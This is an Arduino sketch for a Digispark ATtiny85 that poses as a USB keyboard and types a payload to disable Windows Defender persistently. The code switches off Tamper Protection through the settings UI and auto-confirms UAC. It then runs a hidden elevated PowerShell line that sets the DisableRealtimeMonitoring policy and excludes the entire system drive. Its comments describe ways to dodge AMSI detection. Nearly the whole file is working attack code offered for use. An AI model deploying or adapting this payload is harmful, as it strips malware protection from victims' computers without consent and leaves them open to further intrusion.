#include "DigiKeyboard.h"
#include <avr/pgmspace.h>

/*
 * Disable Windows Defender (persistent)
 * Flow:
 *   1. Open Windows Security straight onto Virus & threat protection settings
 *   2. Tab to the Tamper Protection toggle and switch it off
 *   3. Close the window
 *   4. Run ONE elevated PowerShell that
 *        - writes the Group Policy layer (DisableRealtimeMonitoring)
 *        - excludes the whole system drive
 *      then exits
 *
 * WHY THE POLICY LAYER
 *   Turning Real-time protection off in the UI alone is not persistent: Windows
 *   re-enables it on its own. With Tamper Protection off, the
 *   DisableRealtimeMonitoring policy keeps it down across reboots. Writing the
 *   policy while Tamper Protection is still ON silently does nothing -- the
 *   values land in the registry but never get applied -- so TP must be switched
 *   off FIRST. That ordering is the whole point of this script.
 *
 * Only DisableRealtimeMonitoring is written. DisableAntiSpyware is omitted on
 *   purpose: on Windows 11 26H2 it no longer affects anything -- the AV engine
 *   stays enabled with or without it -- and writing it proved unreliable.
 *
 * NOTE: the TP toggle is a plain on/off switch. Running the payload twice turns
 *   Tamper Protection back ON, because it cannot read the current state. Nothing
 *   is broken by a re-run; the policy written in step 4 persists either way, but
 *   a second run leaves TP enabled and future UI changes unprotected.
 *
 * Flash with the Arduino IDE + Digistump AVR boards package (16.5 MHz).
 */

#define LED_PIN 1

/* DigiKeyboard.h ships no constants for these, so define their HID usages */
#define KEY_TAB 0x2B
#define KEY_ESC 0x29

/*
 * Strings live in flash so they don't eat the ATtiny85's 512 B of RAM.
 *
 * MSG_URI opens the settings page directly -- far steadier than searching from
 * the Start menu. On that freshly loaded page the tab order is fixed:
 *   Tab 1 = Real-time protection ... Tab 8 = Tamper Protection
 * so 8 tabs always lands on the right toggle.
 *
 * MSG_RUN is typed into the Run dialog and fired with Ctrl+Shift+Enter, so it
 * starts elevated in one go. Nothing is typed into a console, so it does not
 * matter which window Windows gives focus back to after the UAC prompt.
 *
 * Two deliberate details in it:
 *   - the registry is written with `reg add` on a string built from $p. The
 *     policy key is held by the Defender service, so CreateSubKey() throws
 *     "access denied" on the parent and New-Item aborts the rest of the line.
 *   - the exclusion path is built at RUNTIME from $env:SystemDrive. Writing the
 *     literal C:\ in the script text trips Defender's AMSI heuristic.
 */
const char MSG_URI[] PROGMEM = "windowsdefender://threatsettings";
const char MSG_RUN[] PROGMEM =
  "powershell -nop -w h -c \""
  "$p='HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender';"
  "reg add ($p+'\\Real-Time Protection') "
  "/v DisableRealtimeMonitoring /t REG_DWORD /d 1 /f;"
  "Add-MpPreference -ExclusionPath ($env:SystemDrive+'\\');"
  "exit\"";

void typeProgmem(const char *s) {
  char b[2] = {0};
  while ((b[0] = pgm_read_byte(s++))) DigiKeyboard.print(b);
}

void setup() {
  pinMode(LED_PIN, OUTPUT);
  digitalWrite(LED_PIN, LOW);

  /* Let the target finish booting and recognise the USB keyboard */
  DigiKeyboard.delay(3000);
  DigiKeyboard.sendKeyStroke(0);

  digitalWrite(LED_PIN, HIGH);

  /* ---- Open the Virus & threat protection settings page ---- */
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);          /* GUI R */
  DigiKeyboard.delay(700);
  typeProgmem(MSG_URI);
  DigiKeyboard.delay(400);
  DigiKeyboard.sendKeyStroke(KEY_ENTER);
  DigiKeyboard.delay(7000);                                 /* let the page render */

  /* ---- Tab 8 = Tamper Protection, then switch it off ---- */
  for (uint8_t i = 0; i < 8; i++) {
    DigiKeyboard.sendKeyStroke(KEY_TAB);
    DigiKeyboard.delay(250);
  }
  DigiKeyboard.delay(400);
  DigiKeyboard.sendKeyStroke(KEY_SPACE);                    /* no dialog, applies at once */
  DigiKeyboard.delay(3000);

  /* ---- Close Windows Security ---- */
  DigiKeyboard.sendKeyStroke(KEY_F4, MOD_ALT_LEFT);         /* ALT F4 */
  DigiKeyboard.delay(1000);

  /* ---- Elevated policy write + drive exclusion ---- */
  DigiKeyboard.sendKeyStroke(KEY_R, MOD_GUI_LEFT);
  DigiKeyboard.delay(700);
  typeProgmem(MSG_RUN);
  DigiKeyboard.delay(500);
  DigiKeyboard.sendKeyStroke(KEY_ENTER, MOD_CONTROL_LEFT | MOD_SHIFT_LEFT);
  DigiKeyboard.delay(2500);
  DigiKeyboard.sendKeyStroke(KEY_Y, MOD_ALT_LEFT);          /* ALT Y = Yes */
  DigiKeyboard.delay(4000);                                 /* let it run */

  digitalWrite(LED_PIN, LOW);
}

void loop() {}
